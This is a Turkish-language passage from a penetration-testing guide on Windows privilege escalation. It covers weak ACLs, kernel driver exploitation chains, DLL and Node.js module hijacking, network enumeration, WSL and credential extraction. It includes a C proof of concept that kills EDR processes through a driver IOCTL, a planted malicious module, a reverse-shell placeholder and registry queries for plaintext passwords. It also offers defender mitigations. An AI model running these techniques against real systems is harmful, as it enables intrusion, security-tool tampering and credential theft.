#### <span class="translation-source-anchor" id="printer-driver-support-dll-permissions"></span>Yazıcı sürücüsü destek DLL'lerinin izinleri

Yüklü bir yazıcı sürücüsü destek DLL'lerini `C:\ProgramData` altında tutabilir ve bunları daha ayrıcalıklı bir yazdırma işleminde yükleyebilir. Yazıcı WMI envanter sorgusu engellense bile üst dizinler ve yeniden ayrıştırma noktaları dahil olmak üzere sürücü dizini ve DLL ACL'lerini inceleyin. [Ricoh yazıcı sürücüsü sorunu CVE-2019-19363](https://www.ricoh.com/info/2020/0122_1) için bildirilen yol şuydu: `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz`; [orijinal açıklama](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/), DLL'lerin `PrintIsolationHost.exe` tarafından yüklenmesini anlatıyor. Yazılabilir bir ACL yalnızca bir ipucudur: reddetme girdilerinden sonra etkili yazma erişimini, ilgili sürücünün kurulu olup olmadığını ve dosyayı ayrıcalıklı bir kimlikle yükleyip yüklemediğini ve satıcının güncel sürücüsünün ya da güvenlik programının bu sorunu giderip gidermediğini doğrulayın. Yalnızca dizin adına veya sürümüne bakarak sürücünün savunmasız olduğu sonucuna varmayın.

### <span class="translation-source-anchor" id="write-permissions"></span>Yazma İzinleri

Bazı özel dosyaları okumak için bir yapılandırma dosyasını değiştirip değiştiremeyeceğinizi veya Yönetici hesabıyla yürütülecek bir ikili dosyayı değiştirip değiştiremeyeceğinizi kontrol edin (schedtasks).

Sistemde zayıf klasör/dosya izinlerini bulmanın bir yolu şunu yapmaktır:

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### <span class="translation-source-anchor" id="notepad-plugin-autoload-persistenceexecution"></span>Notepad++ eklentilerinin otomatik yüklenmesi yoluyla kalıcılık/yürütme

Notepad++, `plugins` alt klasörlerindeki tüm eklenti DLL'lerini otomatik olarak yükler. Yazılabilir taşınabilir bir kurulum/kopya varsa, kötü amaçlı bir eklentiyi bırakmak her başlatmada ( `notepad++.exe` içinde; `DllMain` ve eklenti geri çağrıları dahil) kodun otomatik olarak yürütülmesini sağlar.

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="run-at-startup"></span>Başlangıçta çalıştırma

**Başka bir kullanıcı tarafından yürütülecek bir kayıt defteri girdisinin veya ikili dosyanın üzerine yazıp yazamayacağınızı kontrol edin.**\
Ayrıcalıkları yükseltmek için ilgi çekici **otomatik başlatma konumları** hakkında daha fazla bilgi edinmek için **aşağıdaki sayfayı** **okuyun** :


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### <span class="translation-source-anchor" id="drivers"></span>Sürücüler

Sürücü bellek bozulması ilkel işlemleri ve ilkel işlem sonrası kullanımlar için [Windows çekirdeği araştırma dizini](../../binary-exploitation/windows-kernel-exploitation/README.md) ile başlayın. Dosya işlemi yarışları ve erişim denetimi hataları aşağıda bağlantılı olmaya devam ediyor.

Olası **üçüncü taraf, şüpheli/savunmasız** sürücüleri arayın

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

Bir sürücü, çekirdekte keyfi okuma/yazma olanağı (kötü tasarlanmış IOCTL işleyicilerinde sık görülür) sunuyorsa, doğrudan çekirdek belleğinden bir SYSTEM belirtecini çalarak ayrıcalıklarınızı yükseltebilirsiniz.<sup>[[13]](#references)</sup> Adım adım tekniği burada görebilirsiniz:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

Windows çekirdeğinden yararlanmayla ilgili materyaller:

Kullanıcı tarafından yazılabilir okuma/yazma kayıtlarına sahip çekirdek modu halka arabellek örneği için [USB MIDI döngülü akış varyantına](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming) bakın.

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

Savunmasız çağrının saldırganın denetimindeki bir Object Manager yolunu açtığı yarış durumu hatalarında, aramayı bilerek yavaşlatmak (maksimum uzunlukta bileşenler veya derin dizin zincirleri kullanarak) bu süreyi mikrosaniyelerden onlarca mikrosaniyeye çıkarabilir:

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### <span class="translation-source-anchor" id="cancel-safe-queue-uafs-paged-pool-disclosures-and-io-ring-pivots"></span>İptal güvenli kuyruklardaki UAF'ler, sayfalanmış havuz ifşaları ve I/O ring yön değiştirmeleri

Bazı Windows çekirdek LPE zincirleri, tek başlarına zayıf olan iki hatadan oluşturulabilir: kuyruk kilidi hâlâ tutulurken bir isteği/CBD'yi serbest bırakan **iptal güvenli kuyruk yaşam süresi yarışı** ve `RtlCopyToUser` sırasında serbest bırakılmış sayfalanmış havuz tahsisini açığa çıkaran **kopyalamadan önce kilidin bırakılması** .<sup>[[29]](#references)</sup>

Denetim ve istismar notları:

- **Kilit altında serbest bırakma + ardından iptal**: başarı yolunun **Acquire -> CompleteRequest/free -> Release** işlemlerini, iptal yolunun ise **Acquire -> RemoveIo(stale pointer) -> Release -> CompleteCanceledIo** işlemlerini yaptığı durumları arayın. Başarı yolu, CBDQ/CSQ kilidini bırakmadan önce `FltCompletePendedPreOperation` / `FltpFreeIrpCtrl` noktasına ulaşırsa, `NtCancelIoFileEx -> IopCsqCancelRoutine` içinde engellenmiş bir iş parçacığı daha sonra devam edip serbest bırakılmış bir `PFLT_CALLBACK_DATA` nesnesini sürücünün kaldırma geri çağrısına geçirebilir.
- Serbest bırakılan kuyruk nesnesini aynı boyutta, saldırganın denetimindeki bir sayfalanmış havuz tahsisiyle **yeniden tahsis edin** . `NPFS` Veri Kuyruğu Girdileri kullanışlıdır; yük ve boyut denetlenebilir, ayrıca bunları daha sonra pipe okuma/peek işlemleriyle yoklayabilirsiniz. Serbest bırakılan nesne liste bağlantıları içeriyorsa, sürücünün özgün liste başında durması yerine saldırganın tanımladığı istek yapılarını tekrar tekrar işlemesi için bu bağlantıları **kullanıcı belleğindeki sahte istek düğümlerinden oluşan döngüsel bir listeyle** üzerine yazın.
- **Öngörülebilir bir yazmayı geliştirin**: sahte istek, muhasebe yazmalarında kullanılan iç içe bağlam işaretçisini (zaman damgaları / QPC / başvuru sayacı yakını alanları) başka yere yönlendirirse, **adresi denetlenebilir ancak değeri denetlenemeyen** bir çekirdek yazması elde edebilirsiniz. Bu durumda, son bir kod/veri işaretçisi yerine püskürtülmüş bir havuz nesnesinin **length/size** alanını hedefleyin; ardından bozulmuş nesne **sınır dışı sayfalanmış havuz okuması** sağlayana kadar püskürtmeyi numaralandırın.
- **Yarışılabilir ifşa örüntüsü**: `ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)` işlemini yapan her sistem çağrısı güçlü bir adaydır. Saldırgan kopyalanan arabelleği büyütebildiğinde güvenilirlik artar (örneğin serileştiricinin son ayırma boyutunu artıran çok sayıda liste/kaynak girdisi ekleyerek); çünkü daha uzun kopyalama, makinenin çökmesine yol açmadan değiştirme penceresini genişletir.
- **İşaretçi bakımından zengin doldurma hedefleri**: Windows **I/O ring** kayıtlı arabellek dizileri, sayfalanmış havuz boyutları saldırgan tarafından denetlenebildiği (`8 * regBufferCnt`) ve her öğe bir `_IOP_MC_BUFFER_ENTRY` çekirdek işaretçisi olduğu için mükemmel ifşa hedefleridir. Bu dizilerden birini sızdırın, çevresindeki `IORING_OBJECT` yapısını kurtarın, ardından **`RegBuffers`** ve **`RegBuffersCount`** değerlerini bozun; böylece sonraki I/O ring işlemleri saldırganın sahte girdilerini kullanarak rastgele çekirdek okuma/yazma olanağı sağlar. Kullanılabilir tek yazma işlemi sabit bir bayt veriyorsa (örneğin `KUSER_SHARED_DATA+0x14` üzerinden), `0x0101010101010101` gibi yinelenen baytlardan oluşan bir kullanıcı işaretçisi oluşturmak için **örtüşen hizasız yazmalar** kullanın, bunu `VirtualAlloc` ile eşleyin, ve sahte kayıtlı arabellek dizisini buraya yerleştirin.<sup>[[30]](#references)</sup>

Yararlı hata ayıklama göstergeleri:

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

Bozulmuş I/O ring üzerinden rastgele çekirdek okuma/yazma elde ettiğinizde, standart ilkel sonrası iş akışını kullanarak SYSTEM belirtecini çalın:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### <span class="translation-source-anchor" id="registry-hive-memory-corruption-primitives"></span>Kayıt defteri kovanı belleği bozulması ilkelleri

Modern kovan güvenlik açıkları, özel bir sürücü olmadan belirleyici bellek yerleşimleri düzenlemenize, yazılabilir HKLM/HKU alt anahtarlarından yararlanmanıza ve meta veri bozulmasını çekirdek sayfalanmış havuz taşmalarına dönüştürmenize olanak tanır. Tüm zinciri burada öğrenin:

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### <span class="translation-source-anchor" id="rtlqueryregistryvalues-direct-mode-type-confusion-from-attacker-controlled-paths"></span>Saldırgan denetimindeki yollar üzerinden `RtlQueryRegistryValues` doğrudan mod türü karışıklığı

Bazı sürücüler kullanıcı alanından bir kayıt defteri yolu kabul eder, yalnızca yolun geçerli bir UTF-16 dizesi olduğunu doğrular ve ardından `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)` işlevini `RTL_QUERY_REGISTRY_DIRECT` ile `int readValue` gibi bir yığın skalerine çağırır. `RTL_QUERY_REGISTRY_TYPECHECK` eksikse, `EntryContext` geliştiricinin beklediği türe göre değil, kayıt defterindeki **gerçek** türe göre yorumlanır.

Bu, işe yarar iki ilkel oluşturur:<sup>[[24]](#references)[[25]](#references)</sup>

- **Kandırılmış aracı / oracle**: kullanıcı denetimindeki mutlak bir `\Registry\...` yolu, sürücünün saldırganın seçtiği anahtarları sorgulamasına, dönüş kodları/günlükler üzerinden varlıklarını sızdırmasına ve bazen çağıranın doğrudan erişemediği değerleri okumasına olanak tanır.
- **Çekirdek belleği bozulması**: `&readValue` gibi bir skaler hedef, kayıt defteri değeri türüne bağlı olarak `REG_QWORD`, `UNICODE_STRING` veya boyutlandırılmış ikili arabellek gibi yorumlanarak tür karışıklığına uğrar.

Uygulamaya yönelik istismar notları:

- **Windows 8 ve üzerindeki azaltım**: sorgu `RTL_QUERY_REGISTRY_DIRECT` ile ancak `RTL_QUERY_REGISTRY_TYPECHECK` olmadan bir **güvenilmeyen kovana** erişirse, çekirdek çağrıları `KERNEL_SECURITY_CHECK_FAILURE (0x139)` ile çöker. İstismar edilebilirliği korumak için değerleri `HKCU` altında hazırlamak yerine **güvenilir sistem kovanlarının içindeki saldırgan tarafından yazılabilir anahtarları** arayın.
- **Güvenilir kovanda hazırlama**: `\Registry\Machine` altındaki yazılabilir alt anahtarları sıralamak için NtObjectManager'ı kullanın ve korumalı alan bağlamlarından erişilebilen anahtarları bulmak üzere taramayı çoğaltılmış bir **düşük bütünlük düzeyli** belirteçle yeniden çalıştırın:<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`**: 4 baytlık bir `int` değişkenine yapılan 8 baytlık doğrudan yazma, bitişik yığın verilerini bozar ve yakındaki bir geri çağırma/işlev işaretçisinin üzerine kısmen yazabilir.
- **`REG_SZ` / `REG_EXPAND_SZ`**: doğrudan mod, `EntryContext` değerinin bir `UNICODE_STRING` işaret etmesini bekler. Kod önce saldırgan denetimindeki bir `REG_DWORD` değerini yığın skalerine yükler ve ardından aynı arabelleği bir dize okuması için yeniden kullanırsa, saldırgan `Length`/`MaximumLength` değerlerini denetler ve `Buffer` işaretçisini kısmen etkileyerek kısmen denetimli bir çekirdek yazması elde eder.
- **`REG_BINARY`**: büyük ikili verilerde doğrudan mod, `EntryContext` konumundaki ilk `LONG` değerini işaretli arabellek boyutu olarak ele alır. Önceki bir `REG_DWORD` okuması, yeniden kullanılan skaler değişkende saldırganın kontrolündeki **negatif** bir değer bırakırsa, sonraki `REG_BINARY` sorgusu saldırganın baytlarını doğrudan bitişik yığın yuvalarına kopyalar; bu da çoğu zaman geri çağırma işaretçisinin tamamını üzerine yazmanın en kolay yoludur.

Etkili bir arama kalıbı: **aynı yığın değişkenine yeniden başlatmadan farklı türlerde kayıt defteri okumaları yapmak**. `RTL_REGISTRY_ABSOLUTE`, `RTL_QUERY_REGISTRY_DIRECT`, yeniden kullanılan `EntryContext` işaretçileri ve ilk kayıt defteri okumasının ikinci okumanın yapılıp yapılmayacağını belirlediği kod yolları için arama yapın.

#### <span class="translation-source-anchor" id="abusing-missing-file_device_secure_open-on-device-objects-lpe--edr-kill"></span>Aygıt nesnelerinde FILE_DEVICE_SECURE_OPEN eksikliğini kötüye kullanma (LPE + EDR'yi devre dışı bırakma)

Bazı imzalı üçüncü taraf sürücüler, IoCreateDeviceSecure ile güçlü bir SDDL kullanarak aygıt nesneleri oluşturur ancak DeviceCharacteristics içinde FILE_DEVICE_SECURE_OPEN bayrağını ayarlamayı unutur. Bu bayrak olmadığında aygıt, ek bir bileşen içeren bir yol üzerinden açılırken güvenli DACL uygulanmaz; böylece ayrıcalıksız herhangi bir kullanıcı aşağıdaki gibi bir ad alanı yolu kullanarak tanıtıcı alabilir:<sup>[[14]](#references)</sup>

- \\ .\\DeviceName\\aherhangi bir şey
- \\ .\\amsdk\\anyfile (gerçek dünyadan bir örnek)

Kullanıcı aygıtı açabildiğinde, sürücünün sunduğu ayrıcalıklı IOCTL'ler LPE ve kurcalama amacıyla kötüye kullanılabilir. Gerçek dünyada gözlemlenen yeteneklere örnekler:
- Herhangi bir süreç için tam erişimli tanıtıcılar döndürme (belirteç hırsızlığı / DuplicateTokenEx/CreateProcessAsUser aracılığıyla SYSTEM kabuğu).
- Sınırsız ham disk okuma/yazma (çevrimdışı kurcalama, önyükleme zamanı kalıcılık hileleri).
- Protected Process/Light (PP/PPL) dâhil rastgele süreçleri sonlandırma; böylece kullanıcı modundan çekirdek üzerinden AV/EDR'yi devre dışı bırakma.

Asgari PoC kalıbı (kullanıcı modu):
```c
// Example based on a vulnerable antimalware driver
#define IOCTL_REGISTER_PROCESS  0x80002010
#define IOCTL_TERMINATE_PROCESS 0x80002048

HANDLE h = CreateFileA("\\\\.\\amsdk\\anyfile", GENERIC_READ|GENERIC_WRITE, 0, 0, OPEN_EXISTING, 0, 0);
DWORD me = GetCurrentProcessId();
DWORD target = /* PID to kill or open */;
DeviceIoControl(h, IOCTL_REGISTER_PROCESS,  &me,     sizeof(me),     0, 0, 0, 0);
DeviceIoControl(h, IOCTL_TERMINATE_PROCESS, &target, sizeof(target), 0, 0, 0, 0);
```

Geliştiriciler için azaltıcı önlemler
- DACL ile kısıtlanması amaçlanan aygıt nesnelerini oluştururken daima FILE_DEVICE_SECURE_OPEN ayarlayın.
- Ayrıcalıklı işlemler için çağıranın bağlamını doğrulayın. Süreç sonlandırmaya veya tanıtıcı döndürmeye izin vermeden önce PP/PPL denetimleri ekleyin.
- IOCTL'leri kısıtlayın (erişim maskeleri, METHOD_*, girdi doğrulaması) ve doğrudan çekirdek ayrıcalıkları yerine aracı kullanılan modelleri değerlendirin.

Savunmacılar için tespit fikirleri
- Şüpheli aygıt adlarına (ör. \\ .\\amsdk*) yönelik kullanıcı modu açma işlemlerini ve kötüye kullanıma işaret eden belirli IOCTL dizilerini izleyin.
- Microsoft'un savunmasız sürücü engelleme listesini (HVCI/WDAC/Smart App Control) uygulayın ve kendi izin/engelleme listelerinizi güncel tutun.


## <span class="translation-source-anchor" id="path-dll-hijacking"></span>PATH DLL ele geçirme

**PATH üzerinde bulunan bir klasörde yazma izniniz** varsa, bir süreç tarafından yüklenen DLL'i ele geçirerek **ayrıcalıklarınızı yükseltebilirsiniz**.<sup>[[2]](#references)</sup>

PATH içindeki tüm klasörlerin izinlerini denetleyin:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Bu denetimin nasıl kötüye kullanılacağı hakkında daha fazla bilgi için:


{{#ref}}
dll-hijacking/writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

## <span class="translation-source-anchor" id="nodejs--electron-module-resolution-hijacking-via-cnode_modules"></span>`C:\node_modules` üzerinden Node.js / Electron modül çözümleme ele geçirmesi

Bu, **Windows denetimsiz arama yolu** türünün bir çeşididir ve `require("foo")` gibi yalın bir içe aktarma yaptıklarında ve beklenen modül **bulunamadığında** **Node.js** ve **Electron** uygulamalarını etkiler.<sup>[[20]](#references)</sup>

Node, dizin ağacında yukarı doğru ilerleyerek her üst dizindeki `node_modules` klasörlerini denetler. Windows'ta bu arama sürücü kök dizinine kadar ulaşabilir; dolayısıyla `C:\Users\Administrator\project\app.js` konumundan başlatılan bir uygulama şuraları yoklayabilir:<sup>[[21]](#references)</sup>

1. `C:\Users\Administrator\project\node_modules\foo`
2. `C:\Users\Administrator\node_modules\foo`
3. `C:\Users\node_modules\foo`
4. `C:\node_modules\foo`

**Düşük ayrıcalıklı bir kullanıcı** `C:\node_modules` oluşturabiliyorsa, buraya kötü amaçlı bir `foo.js` (veya paket klasörü) yerleştirip **daha yüksek ayrıcalıklı bir Node/Electron işleminin** eksik bağımlılığı çözümlemesini bekleyebilir. Yük, kurban işlemin güvenlik bağlamında çalışır; bu nedenle hedef yönetici olarak, yükseltilmiş zamanlanmış görev/hizmet sarmalayıcısından ya da otomatik başlatılan ayrıcalıklı bir masaüstü uygulamasından çalıştığında bu durum **LPE** 'ye dönüşür.

Bu özellikle şu durumlarda yaygındır:

- bir bağımlılık `optionalDependencies` içinde bildirilmiştir<sup>[[22]](#references)</sup>
- üçüncü taraf bir kitaplık `require("foo")` çağrısını `try/catch` içine alır ve hata durumunda çalışmaya devam eder
- bir paket üretim derlemelerinden kaldırılmış, paketleme sırasında dahil edilmemiş veya yüklenememiştir
- güvenlik açığına neden olan `require()` çağrısı, ana uygulama kodunda değil, bağımlılık ağacının derinliklerindedir

### <span class="translation-source-anchor" id="hunting-vulnerable-targets"></span>Güvenlik açığı bulunan hedefleri araştırma

Çözümleme yolunu kanıtlamak için **Procmon** kullanın:<sup>[[23]](#references)</sup>

- `Process Name` = hedef yürütülebilir dosya (`node.exe`, Electron uygulamasının EXE dosyası veya sarmalayıcı işlemi) ölçütüne göre filtreleyin
- `Path` alanında `contains` `node_modules` olanları filtreleyin
- `NAME NOT FOUND` kayıtlarına ve `C:\node_modules` altındaki son başarılı açma işlemine odaklanın

Paketinden çıkarılmış `.asar` dosyalarında veya uygulama kaynaklarında kod incelemesi için yararlı örüntüler:

```bash
rg -n 'require\\("[^./]' .
rg -n "require\\('[^./]" .
rg -n 'optionalDependencies' .
rg -n 'try[[:space:]]*\\{[[:space:][:print:]]*require\\(' .
```

### <span class="translation-source-anchor" id="exploitation"></span>İstismar

1. Procmon veya kaynak kodu incelemesiyle **eksik paket adını** belirleyin.
2. Henüz yoksa kök arama dizinini oluşturun:

```powershell
mkdir C:\node_modules
```

3. Tam olarak beklenen adla bir modül yerleştirin:

```javascript
// C:\node_modules\foo.js
require("child_process").exec("calc.exe")
module.exports = {}
```

4. Kurban uygulamayı tetikleyin. Uygulama `require("foo")` çağrısı yapmaya çalışır ve meşru modül yoksa Node, `C:\node_modules\foo.js` dosyasını yükleyebilir.

Bu örüntüye uyan eksik isteğe bağlı modüllere gerçek dünyadan örnek olarak `bluebird` ve `utf-8-validate` verilebilir; ancak yeniden kullanılabilir olan **tekniktir** : ayrıcalıklı bir Windows Node/Electron işleminin çözümleyeceği herhangi bir **eksik yalın içe aktarmayı** bulun.

### <span class="translation-source-anchor" id="detection-and-hardening-ideas"></span>Tespit ve güçlendirme önerileri

- Bir kullanıcı `C:\node_modules` oluşturduğunda veya buraya yeni `.js` dosyaları/paketleri yazdığında uyarı verin.
- `C:\node_modules\*` konumundan okuma yapan yüksek bütünlüklü süreçleri araştırın.
- Üretimde tüm çalışma zamanı bağımlılıklarını paketleyin ve `optionalDependencies` kullanımını denetleyin.
- Üçüncü taraf kodları, sessiz `try { require("...") } catch {}` kalıpları açısından inceleyin.
- Kitaplık destekliyorsa isteğe bağlı yoklamaları devre dışı bırakın (örneğin, bazı `ws` dağıtımları eski `utf-8-validate` yoklamasını `WS_NO_UTF_8_VALIDATE=1` ile önleyebilir).

## <span class="translation-source-anchor" id="network"></span>Ağ

### <span class="translation-source-anchor" id="shares"></span>Paylaşımlar

```bash
net view #Get a list of computers
net view /all /domain [domainname] #Shares on the domains
net view \\computer /ALL #List shares of a computer
net use x: \\computer\share #Mount the share locally
net share #Check current shares
```

### <span class="translation-source-anchor" id="hosts-file"></span>hosts dosyası

hosts dosyasında sabit kodlanmış bilinen başka bilgisayarlar olup olmadığını kontrol edin

```
type C:\Windows\System32\drivers\etc\hosts
```

### <span class="translation-source-anchor" id="network-interfaces--dns"></span>Ağ Arayüzleri ve DNS

```
ipconfig /all
Get-NetIPConfiguration | ft InterfaceAlias,InterfaceDescription,IPv4Address
Get-DnsClientServerAddress -AddressFamily IPv4 | ft
```

### <span class="translation-source-anchor" id="open-ports"></span>Açık Bağlantı Noktaları

Dışarıdan **kısıtlanmış hizmetleri** kontrol edin

```bash
netstat -ano #Opened ports?
```

Yerel bir dinleyici için PID'yi süreç sahibi, yürütülebilir dosya yolu ve onu başlatan hizmet veya zamanlanmış görevle ilişkilendirin. Bir uzaktan denetim hizmeti, yalnızca kimlik doğrulaması ve komut denetimleri izin veriyorsa masaüstü kullanıcısı olarak erişim sağlayabilir. Daha yüksek ayrıcalıklı bir hesapla çalışan özel bir TCP uygulaması ayrı bir inceleme hedefidir: dinleyici ve ikili dosya yolu pasif ipuçlarıdır; kimliği doğrulanmış bir bellek bozulması yolu ise söz konusu ikili dosyanın ve erişilebilir girdisinin analiz edilmesini gerektirir. Açığa çıkmış bir bağlantı noktası bir sistem sürecine ait görünüyorsa, arka uç hizmetini atfetmeden önce [`netsh interface portproxy show all`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface) ile karşılaştırın; tek başına bir yönlendirme kuralı, hedefin erişilebilir veya savunmasız olduğunu kanıtlamaz.

### <span class="translation-source-anchor" id="routing-table"></span>Yönlendirme Tablosu

```
route print
Get-NetRoute -AddressFamily IPv4 | ft DestinationPrefix,NextHop,RouteMetric,ifIndex
```

### <span class="translation-source-anchor" id="arp-table"></span>ARP Tablosu

```
arp -A
Get-NetNeighbor -AddressFamily IPv4 | ft ifIndex,IPAddress,L
```

### <span class="translation-source-anchor" id="firewall-rules"></span>Güvenlik Duvarı Kuralları

[**Güvenlik duvarıyla ilgili komutlar için bu sayfayı kontrol edin**](../basic-cmd-for-pentesters.md#firewall) **(kuralları listeleme, kural oluşturma, kapatma, kapatma...)**

Ağ numaralandırması için daha fazla[ komut burada](../basic-cmd-for-pentesters.md#network)

### <span class="translation-source-anchor" id="windows-subsystem-for-linux-wsl"></span>Linux için Windows Alt Sistemi (wsl)

```bash
C:\Windows\System32\bash.exe
C:\Windows\System32\wsl.exe
```

`bash.exe` ikili dosyası `C:\Windows\WinSxS\amd64_microsoft-windows-lxssbash_[...]\bash.exe` konumunda da bulunabilir

Kök kullanıcı olursanız herhangi bir bağlantı noktasında dinleme yapabilirsiniz (bir bağlantı noktasını dinlemek için `nc.exe`'yi ilk kez kullandığınızda, GUI üzerinden `nc`'nin güvenlik duvarı tarafından engellenmemesine izin verilip verilmeyeceği sorulur).

```bash
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
```

Bash'i root olarak kolayca başlatmak için `--default-user root` seçeneğini deneyebilirsiniz

`WSL` dosya sistemini `C:\Users\%USERNAME%\AppData\Local\Packages\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\LocalState\rootfs\` klasöründe inceleyebilirsiniz

WSL içindeki Linux `root` kullanıcısı tek başına Windows Yöneticisi hakları vermez. Geçerli Windows kimliği bir dağıtımın dosya sistemini okuyabiliyorsa, kimlik bilgilerini kaydetmiş olabilecek komutlar için kabuk geçmişi dosyalarını ( `/root/.bash_history` dahil) inceleyin; ayrıcalık yükseltme için yine de daha yüksek ayrıcalıklara sahip geçerli bir hesap ve izin verilen bir kimlik doğrulama yolu gerekir. `LocalState\rootfs` düzeni eski WSL kurulumları için geçerlidir; WSL 2, dağıtımı genellikle bir [`ext4.vhdx` sanal diskinde](https://learn.microsoft.com/en-us/windows/wsl/disk-space) depolar. Bu nedenle önce gerçek dağıtımı ve depolama yolunu belirleyin. Otomatik numaralandırma sırasında geçmiş içeriğini yazdırmaktan kaçının.

## <span class="translation-source-anchor" id="windows-credentials"></span>Windows Kimlik Bilgileri

### <span class="translation-source-anchor" id="winlogon-credentials"></span>Winlogon Kimlik Bilgileri

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\Currentversion\Winlogon" 2>nul | findstr /i "DefaultDomainName DefaultUserName DefaultPassword AltDefaultDomainName AltDefaultUserName AltDefaultPassword LastUsedUsername"

#Other way
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultDomainName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v AltDefaultPassword
```

`DefaultUserName` ve `DefaultDomainName` değerlerini kimlik bilgileri olarak değil, hesap bağlamı olarak değerlendirin. Boş olmayan bir `DefaultPassword` veya `AltDefaultPassword` değeri, kayıt defterinde düz metin olarak bulunan bir bulgudur. `AutoAdminLogon=1` ise ancak düz metin parola okunamıyorsa, bu yalnızca bir ipucudur: [Sysinternals Autologon parolayı LSA gizli bilgisi olarak depolayabilir](https://learn.microsoft.com/en-us/sysinternals/downloads/autologon), ve sıradan kayıt defteri okumaları, bu gizli bilginin var olup olmadığını veya alınıp alınamayacağını göstermez. Kimlik bilgilerinin açığa çıktığını bildirmeden önce erişim haklarını ve gerçek oturum açma yapılandırmasını inceleyin.

### <span class="translation-source-anchor" id="credentials-manager--windows-vault"></span>Kimlik bilgileri yöneticisi / Windows kasası

Şuradan [https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)<sup>[[34]](#references)</sup>\
Windows Kasası; **Windows** 'un kullanıcıları **otomatik olarak oturum açtırmak** için kullanabileceği sunuculara, web sitelerine ve diğer programlara ait kullanıcı kimlik bilgilerini depolar. İlk başta bu, kullanıcıların Facebook, Twitter veya Gmail gibi siteler için kimlik bilgilerini depolayıp tarayıcıların otomatik olarak oturum açmasını sağlayabileceği anlamına geliyor gibi görünebilir; ancak sistem böyle çalışmaz.

Windows Kasası, Windows'un kullanıcıları otomatik olarak oturum açtırabileceği kimlik bilgilerini depolar; yani bir kaynağa (sunucuya veya web sitesine) erişmek için kimlik bilgilerine ihtiyaç duyan herhangi bir **Windows uygulaması** , **bu Kimlik Bilgileri Yöneticisi** ve Windows Kasası'ndan yararlanabilir ve kullanıcıların her seferinde kullanıcı adı ve parola girmesi yerine sağlanan kimlik bilgilerini kullanabilir.

Uygulamalar Kimlik Bilgileri Yöneticisi ile etkileşime girmediği sürece, belirli bir kaynağa ait kimlik bilgilerini kullanabileceklerini sanmıyorum. Dolayısıyla uygulamanız kasadan yararlanmak istiyorsa, varsayılan depolama kasasından **o kaynağa ait kimlik bilgilerini istemek için kimlik bilgileri yöneticisiyle iletişim kurmalıdır** .

